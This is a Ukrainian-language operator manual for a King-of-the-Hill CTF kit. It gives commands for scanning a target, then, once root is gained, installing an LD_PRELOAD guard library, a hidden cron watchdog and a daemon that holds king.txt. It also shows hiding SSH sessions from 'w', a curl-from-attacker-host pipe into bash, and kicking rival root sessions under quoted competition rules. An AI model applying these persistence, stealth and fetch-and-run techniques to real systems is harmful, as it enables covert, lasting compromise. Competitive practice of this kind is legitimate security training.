# USAGE — як користуватись kit'ом

Покроково: від «нічого не встановлено» до «гора наша і тримається».
Команди дані з позначкою, **де** їх виконувати:

| Позначка | Де |
|---|---|
| `[WIN]` | Windows-хост (git-bash/PowerShell) — підготовка |
| `[KALI]` | Kali VM, `10.8.<G>.x` |
| `[TARGET]` | ціль `10.0.<G>0.10`, після того як дістали shell |
| `[TARGET/root]` | те саме, але вже з root |

`<G>` — номер нашої групи. `10.8.1.x → 10.0.10.10`, `10.8.8.x → 10.0.80.10`.
Тег команди за замовчуванням — **`mohyla`**; `-t` перекриває.

---

## Де лежить kit (одна адреса, без плутанини)

| Шлях | Що | Чи використовувати |
|---|---|---|
| `~/bestctf-koth/` | робочий репозиторій: `build.sh`, `src/`, `scripts/`, `docs/` | джерело |
| **`~/bestctf-koth/dist/`** | **свіжа збірка, 17 файлів** | **так, це і є kit** |
| `~/ctf/kothkit` | симлінк на `dist/` (зручне ім'я) | так |
| `/root/.kc/` | те, що `deploy.sh` ставить **на цілі** | на цілі, не на Kali |

Усі команди нижче вважають, що kit — це `dist/`. Зручно зафіксувати:

```bash
# [KALI]
K=~/bestctf-koth/dist          # або ~/ctf/kothkit — те саме
T=root@$(bash $K/teamenv.sh --target-only)
```

---

## Коли що запускати: від shell до гори

| Фаза | Що маємо | Команда | Root? |
|---|---|---|:--:|
| розвідка | VPN | `teamenv.sh` | ні |
| розвідка | — | `kothscan.sh -b web` → `summarize.sh` | ні |
| вхід | shell будь-якого юзера | `kothmon.sh -l 1 -o -` (подивитись, хто вже є) | ні |
| privesc | shell | `docs/PRIVESC-LINUX.md` §0 тріаж | ні |
| **root здобуто** | uid 0 | **`deploy.sh`** + доставка бінарників | **так** |
| утримання | root | `kothmon.sh`, `kick.sh`, `kgremove`, `procscan` | так |

---

## Де що запускається — повна матриця

| Скрипт | Kali | Ціль | По stdin на ціль |
|---|:--:|:--:|:--:|
| `build.sh` | так | — | — |
| `verify-kit.sh` | так | — | — |
| `normalize.sh` | так | — | — |
| `install-tools.sh` | так | — | — |
| `push.sh` | так | — | — |
| `teamenv.sh` | так | — | — |
| `kothscan.sh` | так | — | — (сам ходить на ціль по ssh) |
| `summarize.sh` | так | — | — |
| **`deploy.sh`** | — | так | **так** |
| **`kothmon.sh`** | так | так | **так** |
| `kingd`, `kingguard.so` | — | так | бінарники: tar через ssh |
| `kgremove`, `procscan` | — | так | те саме |

Операційних скриптів, що торкаються цілі, рівно два: **`deploy.sh`** і
**`kothmon.sh`**. Обидва приймають себе по stdin — на цілі не створюється
жодного зайвого файлу.

### Дві форми запуску (перевірено обидві)

```bash
# [KALI] скорочення, щоб не писати IP щоразу
T=root@$(./teamenv.sh --target-only)     # напр. root@10.0.50.10
```

**Форма A — без аргументів** (працює, але параметри не передати):

```bash
ssh -T "$T" < deploy.sh          # тег за замовчуванням: mohyla
```

Віддалена сторона запускає скрипт як login-shell. `deploy.sh` візьме дефолт
(`mohyla`, preload, 100 мс) — цього достатньо в більшості випадків.

> ⚠ **`kothmon.sh` формою A запускати не можна**: без `-l 1` він стартує живий
> дашборд (нескінченний цикл оновлення) і ssh-виклик просто висить.
> Для нього завжди форма B з `-l 1 -o -`, або явний живий режим — свідомо.

**Форма B — з аргументами** (єдиний спосіб передати прапорці):

```bash
ssh -T "$T" 'bash -s -- -t mohyla'              < deploy.sh
ssh -T "$T" 'bash -s -- --no-preload'           < deploy.sh
ssh -T "$T" 'bash -s -- --interval 50 --ro'     < deploy.sh
ssh -T "$T" 'bash -s -- -l 1 -o - -t mohyla'    < kothmon.sh   # один знімок
ssh -T "$T" 'bash -s'                           < kothmon.sh   # дашборд
```

`--` перед аргументами **обов'язковий**: без нього `bash -s` з'їсть `-t`
як власний прапорець.

> ⚠ Порядок опцій ssh: `ssh -T "$T"`, а не `ssh "$T" -T`. Друге часто працює,
> але частина версій ssh вважає все після хоста віддаленою командою.

### Як файли опиняються в `/root/.kc`

Три різні речі, і плутанина між ними — причина «чому в /root/.kc порожньо»:

| Що | Звідки береться | Чим доставляється |
|---|---|---|
| `kingd`, `kingguard.so`, `kgremove`, `procscan` | `dist/` на Kali | `tar -czf - ... \| ssh 'tar -xzf -'` |
| `deploy.sh`, `kothmon.sh`, `teamenv.sh`, `kick.sh` | `dist/` на Kali | **те саме** — окремим tar-пайпом |
| `king.txt`, `/etc/ld.so.preload`, `/etc/cron.d/.kc` | створює `deploy.sh` | автоматично під час запуску |

`ssh -T "$T" < deploy.sh` везе **лише сам deploy.sh** у пам'ять. Він не може
привезти з собою сусідні файли — це stdin, а не архів.

Тому повна доставка — **один tar-пайп на все**:

```bash
# [KALI] раз на ціль (після кожного ресету)
tar -C ~/ctf/kothkit -czf - \
    kingd kingguard.so kgremove procscan \
    deploy.sh kothmon.sh teamenv.sh kick.sh \
  | ssh -T "$T" 'mkdir -p /root/.kc && tar -C /root/.kc -xzf -'

# [KALI] запустити встановлення
ssh -T "$T" 'bash -s -- -t mohyla' < ~/ctf/kothkit/deploy.sh
```

Якщо забути скрипти у tar'і, `deploy.sh` попередить:

```
deploy: без цих скриптів частина функцій недоступна: kothmon.sh teamenv.sh kick.sh
  достав одним пайпом: ...
```

Демон при цьому все одно підніметься — без них втрачаєш лише `kothmon`/`kick`.

### Повний цикл етапу — 4 команди

```bash
# [KALI]
T=root@$(./teamenv.sh --target-only)

# 1. раз на ціль: бінарники
tar -C ~/ctf/kothkit -czf - \
    kingd kingguard.so kgremove procscan \
    deploy.sh kothmon.sh teamenv.sh kick.sh \
  | ssh -T "$T" 'mkdir -p /root/.kc && tar -C /root/.kc -xzf -'

# 2. взяти гору
ssh -T "$T" 'bash -s -- -t mohyla' < deploy.sh

# 3. перевірити, що гора наша
ssh -T "$T" < kothmon.sh | grep -A1 '## king'

# 4. тримати: дашборд в одному вікні, скан/патч в іншому
ssh -T "$T" < kothmon.sh
```

---

## 0. Перед етапом (один раз, за 30 хв)

### 0.1 Зібрати

```bash
# [WIN] у WSL, не в cmd
wsl -d Ubuntu
cd /mnt/d/OMP/bestctf-koth
./build.sh                      # компіляція, без root
sudo TAG=mohyla ./build.sh --check   # + тести (пишуть /root/king.txt, /etc/ld.so.preload)
```

Очікувано: `dist ready` і `ALL PASS`.

### 0.2 Доставити на Kali

```bash
# [WIN]
bash scripts/push.sh --dest kali@192.168.157.133 -i /mnt/c/Users/User/.ssh/kali_ctf
```

Очікувано: `staged on kali@…:~/ctf/kothkit` і список файлів.

### 0.3 Доставити тулзи на Kali

```bash
# [KALI]
sudo ~/ctf/kothkit/install-tools.sh
~/ctf/kothkit/kothscan.sh -l
```

`-l` показує, що є, а що ні. Мінімум для етапу: `nmap`, `nikto`, `nuclei`, `ffuf`, `whatweb`, `linpeas`.

### 0.4 Вимкнути AI (правило 3.6 — 30% балів)

```bash
# [WIN] закрити VS Code / Cursor / Copilot / будь-які локальні асистенти,
#      у браузері — жодних вкладок з чатами.
#      /etc/hosts-блок: див. docs/RULES-MAP.md §4
```

---

## 1. Етап почався — зайти

```bash
# [KALI]
~/ctf/kothkit/kothscan.sh -H 10.0.<G>0.10 -b web
~/ctf/kothkit/summarize.sh ./runs/latest
```

`summarize.sh` дає фіксований порядок: сервіси → фінгерпринт → nuclei critical/high → шляхи → креденшели → privesc-сигнали.

Перше, що шукати в тріажі: `.git/config`, `.env`, `backup.zip`, `NOPASSWD`, версія софту з відомим CVE.

> ⚠ **Скан видно суперникам.** Кожен `kothscan.sh` — тисяча запитів у спільний
> `access.log`, де є і їхні логи. Скануй **до** захоплення гори й **один раз**;
> деталі та як зменшити слід — `docs/SCANNERS.md` §«Головний ризик: сканер видно».

Далі — `docs/PRIVESC-LINUX.md` §0 (90-секундний тріаж).

---

## 1.4 Звідки взяти свою адресу і ціль

Не вписуй `<G>` руками — він виводиться з VPN-конфігу за правилом 3.2
(`10.8.<G>.x → 10.0.<G>0.10`):

```bash
# [KALI] після підняття тунелю
~/ctf/kothkit/teamenv.sh
# our_ip   = 10.8.5.7
# iface    = wg0
# group    = 5   (правило 3.2: 10.8.<G>.x -> 10.0.<G>0.10)
# target   = 10.0.50.10

# машинний режим — для підстановки в інші скрипти
TARGET=$(~/ctf/kothkit/teamenv.sh --target-only)
./kothscan.sh -H "$TARGET" -b web          # або взагалі без -H: підставить сам
```

`teamenv.sh` читає **живий інтерфейс** (`ip -4 addr`), а не припущення: OpenVPN
видає адресу динамічно, і в `.ovpn` її може не бути. WireGuard-конфіг
(`Address = 10.8.5.7/32`) використовується як запасне джерело.

| Схема | Ціль |
|---|---|
| `10.8.<G>.x` | `10.0.<G>0.10` — автоматично |
| `172.30.88.x`, `10.10.x.x` | не виводиться: вкажи `--target` явно |

---

## 1.5 SSH так, щоб нас не було видно у `w`

`w`, `who` і `last` читають **utmp**: запис створюється, коли ssh відкриває
псевдотермінал (pty). Без pty запису немає — нас не видно в списку сесій.

```bash
# [KALI] неінтерактивна команда: pty не потрібен, і саме він нас видає
ssh -T root@10.0.<G>0.10 'id; cat /root/king.txt'

# [KALI] локальні тунелі теж без pty
ssh -T -N -L 9000:127.0.0.1:6379 root@10.0.<G>0.10
```

| Ситуація | Прапорець | Чому |
|---|---|---|
| виконати команду й вийти | `-T` | pty не потрібен, нас не видно в `w` |
| `ssh -N -L` / `-D` тунель | `-T -N` | те саме |
| `scp` / `rsync` | не потрібно | вони вже без pty |
| **інтерактивний shell** | **без `-T`** | pty потрібен — інакше немає стрілок, `top`, `vim`, `sudo` з паролем, job control |

```bash
# [KALI] інтерактив — навпаки, pty обов'язковий
ssh root@10.0.<G>0.10
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

> **Межа:** `-T` прибирає **запис у utmp**, тобто невидимість для `w`/`who`/`last`.
> Він **не** приховує сам факт з'єднання: `ss -tnp`, `sshd`-лог і `/var/log/auth.log`
> на цілі бачать наш IP і час. Проти уважного суперника `-T` — це «не світитись у
> списку сесій», а не «бути невидимим».
>
> Друга межа: поки ми самі сидимо в інтерактивній сесії (а для роботи це потрібно),
> ми **в** `w`. `-T` має сенс для фонових задач і тунелів, а не для робочої сесії.

---

## 2. Стали root — взяти гору

### 2.0 Передумова: у вас має бути root

Усе в розділі 2 і далі виконується **після** `id` → `uid=0(root)`.
До цього моменту kit не працює: `deploy.sh` починається з перевірки

```bash
[ "$(id -u)" = 0 ] || { echo "deploy: run as root" >&2; exit 1; }
```

і чесно відмовить. Це навмисно — `king.txt` пише root, `/etc/ld.so.preload`
пише root, `chattr +i` ставить root.

**Що можна робити ДО root:**

| Команда | Навіщо |
|---|---|
| `teamenv.sh` | своя адреса і ціль (на Kali) |
| `kothscan.sh` + `summarize.sh` | знайти, де діра |
| `kothmon.sh -l 1 -o -` | подивитись, хто вже на машині й чия гора |
| `docs/PRIVESC-LINUX.md` §0 | тріаж на 90 секунд |

`kothmon.sh` працює й від нерута — під нерутовим shell він просто покаже
менше (не прочитає `/root/king.txt` і чужі `/proc/*/environ`). Для повної
картини — після root.

### 2.1 Доставити kit на ціль

Два способи. **Основний — ssh по stdin** (нижче): на цілі не лишається нічого,
крім того, що ставить сам kit. Http-варіант лишає ще й `.tgz` у `/root/.kc`.

Http-варіант (якщо ssh ще немає):

```bash
# [KALI] у теці з kit'ом
cd ~/ctf/kothkit && tar -czf kit.tgz . && python3 -m http.server 8080
```

```bash
# [TARGET] одна команда, якщо є http
mkdir -p /root/.kc && cd /root/.kc && curl -s http://10.8.<G>.x:8080/kit.tgz | tar -xzf - \
  && bash deploy.sh
```

Але **основний спосіб — без файлів на цілі**, по ssh зі своєї Kali:

```bash
# [KALI]
T=root@$(./teamenv.sh --target-only)

# 1) бінарники (раз на ціль)
tar -C ~/ctf/kothkit -czf - kingd kingguard.so kgremove procscan \
  | ssh -T "$T" 'mkdir -p /root/.kc && tar -C /root/.kc -xzf -'

# 2) сам deploy — скрипт їде по stdin, на диску цілі не лишається
ssh -T "$T" < ~/ctf/kothkit/deploy.sh
```

### 2.2 Що робить `deploy.sh`

```
[1/6] staging /root/.kc            ← 0700, kingd/kgremove/procscan/kothmon/kingguard.so
[2/6] king.txt -> mohyla           ← chattr -i -a перед записом
[3/6] starting kingd               ← pid у /dev/shm/.kc.pid, затримка 100 мс
[4/6] LD_PRELOAD layer             ← /etc/ld.so.preload -> /root/.kc/kingguard.so
[5/6] watchdog cron                ← /etc/cron.d/.kc, kingd --once щохвилини
[6/6] verify                       ← kingd --status
```

Корисні прапорці:

```bash
# [TARGET/root]
bash deploy.sh                      # тег mohyla, preload, 100 мс
bash deploy.sh --no-preload         # тільки демон + cron (тихіше, без ld.so.preload)
bash deploy.sh --interval 50        # агресивніше відновлення
bash deploy.sh --ro                 # + bind-mount ro після кожного запису
```

### 2.3 Перевірити, що гора справді наша

```bash
# [TARGET/root]
/root/.kc/kingd --status        # exit 0 і held=1
cat /root/king.txt              # рівно: mohyla
lsattr /root/king.txt           # --------------e------- (i і a)
```

> **Важливо:** перевіряй **саме те**, що читає скоринг — `cat /root/king.txt`.
> Якщо `kingd --status` каже `held=1`, а `kothmon.sh` — `[NOT OURS]`, значить
> теги розійшлися: `deploy.sh` пише його і в `/root/.kc/tag`, і в
> `/etc/kingguard.tag`, обидва мають збігатися.

---

## 3. Тримати — дашборд

```bash
# [KALI] живий дашборд (працює, доки не натиснеш Ctrl-C)
ssh -T "$T" 'bash -s -- -t mohyla' < ~/ctf/kothkit/kothmon.sh

# [KALI] один знімок (зручно для логу або скрипта)
ssh -T "$T" 'bash -s -- -l 1 -o - -t mohyla' < ~/ctf/kothkit/kothmon.sh

# [TARGET/root] те саме локально, якщо вже сидиш на цілі
/root/.kc/kothmon.sh -t mohyla
/root/.kc/kothmon.sh -l 1 -o /root/.kc/mon.log -t mohyla
```

| Секція | Що показує | На що реагувати |
|---|---|---|
| `king` | вміст, прапорці, mount, inode, mtime | `[NOT OURS]` → щось зламалось |
| `who` | сесії, `last` | новий pts = суперник зайшов |
| `net` | established + listeners | новий listener = чужий бекдор |
| `proc` | шели, трансфери, видалені exe | `python3` з чужим аргументом |
| `hidden` | PID-и повз `ps`, `ld.so.preload` | будь-що → чужий руткіт |
| `tamper` | підмінені бінарники, unix-сокети | `SCRIPT(!) lsattr`, `socket: owner=root` |
| `loot` | writable PATH, свіжі SUID | свіжий SUID = чужий бекдор |
| `flags` | `flag*.txt`, `/usr/games/flag` | безкоштовні бали |

### 3.1 Якщо `hidden` або `tamper` щось показав

```bash
# [TARGET/root] спершу прибрати preload — інакше всі утиліти брешуть
/root/.kc/kgremove --list          # зберегти як доказ для оргів
/root/.kc/kgremove --purge

# [TARGET/root] потім подивитись, хто ховався
/root/.kc/procscan --compare
/root/.kc/procscan --hidden
```

### 3.2 Кік: коли можна і коли не можна

Правила організаторів, дослівно:

> якщо ти root і вбиваєш шел бідного невинного учасника, то не можна
> якщо ви два root'и і одночасно змагаєтесь за вершину, то можете кікати
> але не ставити якийсь скрипт автоматично всіх root'ів крім вас видаляти,
> а одноразово скинути когось з гори та запатчити дірку з якої вони стають root'ами

Що з цього випливає:

| Дія | Дозволено? |
|---|---|
| root скидає **іншого root** | **так** — ви обоє змагаєтесь |
| root скидає **нерут**-учасника | **ні** |
| скрипт, що автоматично прибирає всіх root'ів крім нас | **ні** |
| цикл / cron / systemd, що кікає | **ні** |
| одноразовий кік + патч дірки | **так** |

`kick.sh` реалізує саме це. Він **фізично не може** зробити заборонене:

```bash
# [TARGET/root] спершу подивись, хто є хто
/root/.kc/kick.sh list
#   kali   pts/3   10.8.5.12  нерут — вбивати НЕ МОЖНА
#   root   pts/4   10.8.5.13  ROOT-суперник — можна скинути

# скинути root-суперника (одноразово)
/root/.kc/kick.sh --i-am-root pts 4
/root/.kc/kick.sh --i-am-root pid 4242
```

Вбудовані запобіжники:

| Запобіжник | Що робить |
|---|---|
| `--i-am-root` обов'язковий | без нього скрипт відмовляється: це не автоматизація |
| перевірка `ps -o user=` цілі | якщо не `root` → **ВІДМОВА**, навіть з `--force` |
| `--force` | обходить лише `friends`/`protect`, **не** правило root-vs-root |
| відмова з cron/systemd/без tty | заборонених «скриптів-автоматизаторів» не буде |
| SIGHUP, потім SIGKILL | штатне закриття сесії, а не різанина процесів |
| після кіку друкує нагадування | прибрати ключ/пароль/cron і **запатчити дірку** |

**Обов'язково після кіку** — інакше він повернеться за хвилину:

```bash
# [TARGET/root]
sed -i '/<його-коментар>/d' /root/.ssh/authorized_keys
passwd root
crontab -l | grep -v '<маркер>' | crontab -
# і закрити дірку: docs/PATCH.md
```

**Спостереження лишається read-only** і завжди дозволене:

```bash
who -a
journalctl -u ssh --no-pager | grep -E 'Accepted|session opened' | tail
/root/.kc/kothmon.sh -l 1 -o -
```

### 3.3 Де дивитись, хто взагалі заходив (логи, а не `who`)

`who` читає **utmp**, і туди не потрапляють `ssh -T`, `scp`, `rsync` і взагалі
будь-яка сесія без pty. Тому `who` показує «нікого», коли суперник уже всередині.
Правда — в логах sshd:

```bash
# [TARGET/root] Debian/Ubuntu-сервер
grep -aE 'Accepted|Failed|session opened' /var/log/auth.log | tail -20

# [TARGET/root] Kali, контейнери, будь-що на systemd — auth.log може не існувати
journalctl -u ssh --no-pager | grep -E 'Accepted|Failed|session opened' | tail -20
```

Що шукати:

| Рядок у лозі | Що означає |
|---|---|
| `Accepted publickey for root from 10.8.5.12` | чужий ключ у `authorized_keys` |
| `Failed password for invalid user admin` | брутфорс (сам по собі не страшний) |
| `session opened for user X` без `pts` | `ssh -T` — саме те, чого не видно у `who` |
| `Connection closed by authenticating user` багато разів | перебирають ключі |
| `Received signal 15; terminating` | хтось перезапускає/вбиває sshd |

`kothmon.sh` (секція `auth`) робить це автоматично і **сам визначає джерело**:
`auth.log` → `secure` → `journald`, і пише, звідки взяв. На Kali без
`auth.log` стара версія показувала порожнечу — це було виправлено.

Справжнє вибивання — прибрати точку входу, а не сесію:

```bash
# [TARGET/root] 1. подивитись, хто це
who -u; ss -tnp state established

# 2. прибрати його точку входу (це і є справжнє вибивання)
sed -i '/attacker-key/d' /root/.ssh/authorized_keys
crontab -l -u www-data | grep -v 'curl\|wget\|/tmp/' | crontab -u www-data -

# 3. і лише потім — одноразовий кік сесії
pkill -KILL -t pts/3
```

> ⚠ `while true; do pkill …; done` — **бан** (3.3/3.5). Одноразовий точковий кік — сіра зона, допустимо після закриття дірки.

---

## 4. Патчити (10% балів за поведінку)

Правило 3.3 прямо заохочує закривати дірки, якими зайшли. Рецепти — `docs/PATCH.md`.
Мінімум:

```bash
# [TARGET/root] 1. патч
# 2. сервіс живий
curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1/    # 200
systemctl is-active <service>
# 3. наш експлойт більше не працює — повторити той самий запит
# 4. зафіксувати
echo "$(date -Is) patched <vuln> in <file>" >> /root/.kc/changes.log
```

**Ніколи:** змінювати права/власника `/root/king.txt` (`chmod`/`chown`/`attrib`) — вони належать організаторам, kit їх не чіпає; видаляти файли прапорців; міняти шлях, який читає скоринг; вбивати health-check платформи.

---

## 5. Відкат (перед ресетом або якщо щось пішло не так)

```bash
# [TARGET/root]
/root/.kc/kgremove --purge                       # зняти preload (статичний!)
kill "$(cat /dev/shm/.kc.pid)" 2>/dev/null       # зупинити демон через pidfile
rm -rf /root/.kc /etc/cron.d/.kc /etc/kingguard.tag
chattr -i -a /root/king.txt
```

> `rm` не прибере `/etc/ld.so.preload`, якщо там наш `.so` — він сам себе захищає.
> Тільки `kgremove`.

---

## 6. Windows-ціль

```powershell
# [TARGET] моніторинг
.\kothmon.ps1 -Mode monitor -Tag mohyla

# [TARGET] утримання
.\kothmon.ps1 -Mode hold -Tag mohyla -Path C:\king.txt
.\kothmon.ps1 -Mode hold -Tag mohyla -Path C:\king.txt -NoTask   # без scheduled task

# [TARGET] відкат
.\kothmon.ps1 -Mode hold -Undo -Path C:\king.txt
```

Що ставить `-Mode hold`:
1. атомарний `icacls /inheritance:r /grant:r` — лише User/Administrators/SYSTEM `(F)`;
2. `attrib +R`;
3. відокремлений процес-холдер (блокує видалення), з підтвердженням готовності;
4. scheduled task, що перепризначає тег щохвилини.

**Жодного `deny`-ACE** — `Everyone`/`Users`/`Authenticated Users` містять `SYSTEM`, і deny вимкнув би скоринг для всіх трьох команд.

Перед `-Mode hold` перевір, чи сервіс скорингу сам не пише у файл:

```powershell
(Get-Item C:\king.txt).LastWriteTime   # двічі, з інтервалом 60 с
```
Якщо час змінюється сам — не став `+R` і холдер, вони зупинять скоринг.

---

## 7. Між етапами (машина ресетиться)

```bash
# [TARGET/root] чекліст після ресету
hostname; uname -r                      # та сама машина?
ls -la /root /root/king.txt             # чи є чужий kit
/root/.kc/kgremove --purge 2>/dev/null  # прибрати чуже, якщо є
cd /root/.kc && bash deploy.sh          # підняти своє
kothmon.sh -t mohyla                    # хто вже встиг зайти
```

---

## 8. Швидка шпаргалка

```bash
# [KALI] один раз за етап
T=root@$(~/ctf/kothkit/teamenv.sh --target-only)

# --- доставити бінарники (раз на ціль) ---
tar -C ~/ctf/kothkit -czf - kingd kingguard.so kgremove procscan \
  | ssh -T "$T" 'mkdir -p /root/.kc && tar -C /root/.kc -xzf -'

# --- взяти гору ---
ssh -T "$T" < ~/ctf/kothkit/deploy.sh
ssh -T "$T" 'bash -s -- --interval 50 --ro' < ~/ctf/kothkit/deploy.sh

# --- перевірити ---
ssh -T "$T" 'bash -s -- -l 1 -o - -t mohyla' < ~/ctf/kothkit/kothmon.sh | grep -A2 '## king'
ssh -T "$T" 'cat /root/king.txt; lsattr /root/king.txt'

# --- тримати (живий екран; ctrl-c щоб вийти) ---
ssh -T "$T" 'bash -s -- -t mohyla' < ~/ctf/kothkit/kothmon.sh

# --- чужий руткіт ---
ssh -T "$T" '/root/.kc/kgremove --purge; /root/.kc/procscan --compare'

# --- відкат ---
ssh -T "$T" '/root/.kc/kgremove --purge; kill $(cat /dev/shm/.kc.pid) 2>/dev/null; \
             rm -rf /root/.kc /etc/cron.d/.kc; chattr -i -a /root/king.txt'
```

> `deploy.sh` і `kothmon.sh` є також у `/root/.kc` на цілі — якщо ssh з Kali
> втрачено, їх можна запускати локально.

## 9. Якщо щось не працює

| Симптом | Причина | Що робити |
|---|---|---|
| `kingd --status` exit ≠ 0 | тег не той або файл перезаписали | `deploy.sh` ще раз; звір `cat /root/king.txt` |
| `kothmon.sh` каже `[NOT OURS]`, а `kingd` — `held=1` | теги в `/root/.kc/tag` і `/etc/kingguard.tag` різні | `deploy.sh -t mohyla` (перезапише обидва) |
| `deploy.sh` не стартує демон | лок тримає попередній | `kill $(cat /dev/shm/.kc.pid)`; `deploy.sh` сам це робить |
| `bash: $'\r': command not found` | CRLF у скрипті | `./scripts/normalize.sh` |
| `rm`/`cat` поводяться дивно | ми самі під preload | `/root/.kc/kgremove --purge` |
| `procscan: cannot open /proc` | нема прав / інший namespace | перевір `id`; спробуй з root |
| `kothscan.sh` нічого не знайшов | сервіс на нестандартному порту | `nmap -Pn -p- --min-rate 1000 10.0.<G>0.10` вручну |

---

## 10. Що читати далі

| Файл | Коли |
|---|---|
| `docs/PLAYBOOK.md` | таймлайн етапу |
| `docs/PRIVESC-LINUX.md` | шукаєш root |
| `docs/PRIVESC-WINDOWS.md` | ціль — Windows |
| `docs/PATCH.md` | закриваєш дірку |
| `docs/RULES-MAP.md` | сумніваєшся, чи можна |
| `docs/SCANNERS.md` | який сканер запускати |
| `CHANGELOG.md` | що змінено і чим перевірено |
| `docs/visual.html` | те саме очима: схема шарів, таймлайн, таблиці (відкрити в браузері) |
